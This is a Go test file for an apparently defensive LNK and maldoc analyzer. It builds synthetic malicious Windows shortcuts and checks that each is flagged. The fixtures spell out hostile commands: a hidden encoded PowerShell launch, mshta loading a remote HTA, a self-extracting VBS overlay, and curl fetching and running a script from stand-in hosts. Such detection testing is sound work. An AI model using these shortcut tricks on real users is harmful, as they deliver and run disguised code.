package maldoctrace

import (
	"archive/zip"
	"bytes"
	"context"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/internal/lnktest"
	"github.com/debugactiveprocess/MaldocTrace/report"
)

func findingKinds(r *report.Report) map[string]bool {
	out := map[string]bool{}
	for _, f := range r.StaticFindings {
		out[f.Kind] = true
	}
	return out
}

func TestShortcutPowerShellTricks(t *testing.T) {
	b := lnktest.Builder{
		EnvTarget:    `%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe`,
		Arguments:    strings.Repeat(" ", 120) + "-nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA=",
		IconLocation: `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`, IconIndex: 11,
		ShowCommand: 7, MachineID: "desktop-lure",
	}.Bytes()
	r := AnalyzeFromBytes(context.Background(), b, "Invoice_2026.pdf.lnk", Options{})
	if r.Format != "Windows shortcut (LNK)" || r.Shortcut == nil || r.Verdict != "malicious" {
		t.Fatalf("format %q shortcut %v verdict %s", r.Format, r.Shortcut, r.Verdict)
	}
	k := findingKinds(r)
	for _, want := range []string{"lnk_command", "lnk_padded_arguments", "lnk_icon_spoofing", "lnk_double_extension", "lnk_minimized"} {
		if !k[want] {
			t.Errorf("missing finding %s (have %v)", want, k)
		}
	}
	if !hasCommand(r, "powershell.exe -nop -w hidden -enc") {
		t.Fatalf("commands %v", allCommands(r))
	}
	if r.Commands[0].Discovery != "shortcut" || r.Commands[0].Kind != "PowerShell" {
		t.Fatalf("command %+v", r.Commands[0])
	}
	decoded := false
	for _, p := range r.DecodedPayloads {
		if strings.Contains(p.Content, "Write-Host hi") {
			decoded = true
		}
	}
	if !decoded {
		t.Fatalf("EncodedCommand not decoded: %+v", r.DecodedPayloads)
	}
	if r.Shortcut.MachineID != "desktop-lure" || r.Status != "complete" {
		t.Fatalf("machine %q status %s diags %v", r.Shortcut.MachineID, r.Status, diagMessages(r))
	}
}

func TestShortcutMshtaIndicator(t *testing.T) {
	b := lnktest.Builder{EnvTarget: `C:\Windows\System32\mshta.exe`, Arguments: "https://lure.example.invalid/page.hta"}.Bytes()
	r := AnalyzeFromBytes(context.Background(), b, "a.lnk", Options{})
	found := false
	for _, ioc := range r.Indicators {
		if ioc.Type == "url" && strings.Contains(ioc.Value, "lure.example.invalid/page.hta") {
			found = true
		}
	}
	if !found || !hasCommand(r, "mshta.exe https://lure.example.invalid/page.hta") {
		t.Fatalf("indicators %+v commands %v", r.Indicators, allCommands(r))
	}
}

func TestShortcutPlainProgramIsNotACommand(t *testing.T) {
	// The Start menu's "Command Prompt": a launcher without arguments.
	b := lnktest.Builder{EnvTarget: `%windir%\system32\cmd.exe`, Name: "Command Prompt"}.Bytes()
	r := AnalyzeFromBytes(context.Background(), b, "Command Prompt.lnk", Options{})
	if len(r.Commands) != 0 || r.Verdict == "malicious" || r.Verdict == "suspicious" {
		t.Fatalf("verdict %s commands %v findings %v", r.Verdict, allCommands(r), findingKinds(r))
	}
}

func TestShortcutOverlayAndArchive(t *testing.T) {
	// A shortcut whose command reads a script appended to the .lnk itself,
	// delivered in a ZIP.
	overlay := []byte("Set s = CreateObject(\"WScript.Shell\")\r\ns.Run \"cmd /c whoami > %TEMP%\\o.txt\", 0\r\n" + strings.Repeat("' pad\r\n", 20))
	lnkData := lnktest.Builder{EnvTarget: `C:\Windows\System32\cmd.exe`,
		Arguments: `/c findstr /b "Set s" "%~f0" > %TEMP%\a.vbs & wscript %TEMP%\a.vbs`, Overlay: overlay}.Bytes()
	var zb bytes.Buffer
	zw := zip.NewWriter(&zb)
	w, _ := zw.Create("Scan_0042.lnk")
	w.Write(lnkData)
	zw.Close()
	r := AnalyzeFromBytes(context.Background(), zb.Bytes(), "scan.zip", Options{})
	if r.Verdict != "malicious" {
		t.Fatalf("verdict %s reasons %v", r.Verdict, r.VerdictReasons)
	}
	var sr *report.Report
	for _, c := range r.Children {
		if c.Report.Shortcut != nil {
			sr = c.Report
		}
	}
	if sr == nil {
		t.Fatalf("no shortcut child: %+v", r.Children)
	}
	if !findingKinds(sr)["lnk_overlay"] || sr.Shortcut.OverlaySize != len(overlay) {
		t.Fatalf("overlay finding %v size %d", findingKinds(sr), sr.Shortcut.OverlaySize)
	}
	if !hasCommand(r, "findstr") {
		t.Fatalf("commands %v", allCommands(r))
	}
	if r.Chain == nil || findLayer(r.Chain, func(l *report.Layer) bool { return l.Type == "Windows shortcut (LNK)" }) == nil {
		t.Fatalf("chain has no shortcut layer")
	}
}

func TestShortcutTruncated(t *testing.T) {
	b := lnktest.Builder{EnvTarget: `C:\Windows\System32\cmd.exe`, Arguments: "/c calc"}.Bytes()
	r := AnalyzeFromBytes(context.Background(), b[:0x54], "t.lnk", Options{})
	if r.Format != "Windows shortcut (LNK)" || r.Status != "partial" {
		t.Fatalf("format %q status %s", r.Format, r.Status)
	}
}

func TestShortcutDecoyTarget(t *testing.T) {
	// One field names a document, another the program the arguments
	// belong to: the program is the target, and the mismatch is reported.
	b := lnktest.Builder{EnvTarget: `C:\Users\Public\Invoice.pdf`, RelativePath: `C:\Windows\System32\cmd.exe`, Arguments: "/c start calc"}.Bytes()
	r := AnalyzeFromBytes(context.Background(), b, "Invoice.lnk", Options{})
	if r.Shortcut.Target != `C:\Windows\System32\cmd.exe` || !findingKinds(r)["lnk_target_mismatch"] {
		t.Fatalf("target %q findings %v", r.Shortcut.Target, findingKinds(r))
	}
	// %ComSpec% is cmd.exe.
	b = lnktest.Builder{EnvTarget: `%ComSpec%`, Arguments: "/c curl -o a.vbs https://x.example.invalid/a & a.vbs"}.Bytes()
	r = AnalyzeFromBytes(context.Background(), b, "c.lnk", Options{})
	if !findingKinds(r)["lnk_command"] || len(r.Commands) == 0 {
		t.Fatalf("findings %v commands %v", findingKinds(r), allCommands(r))
	}
}
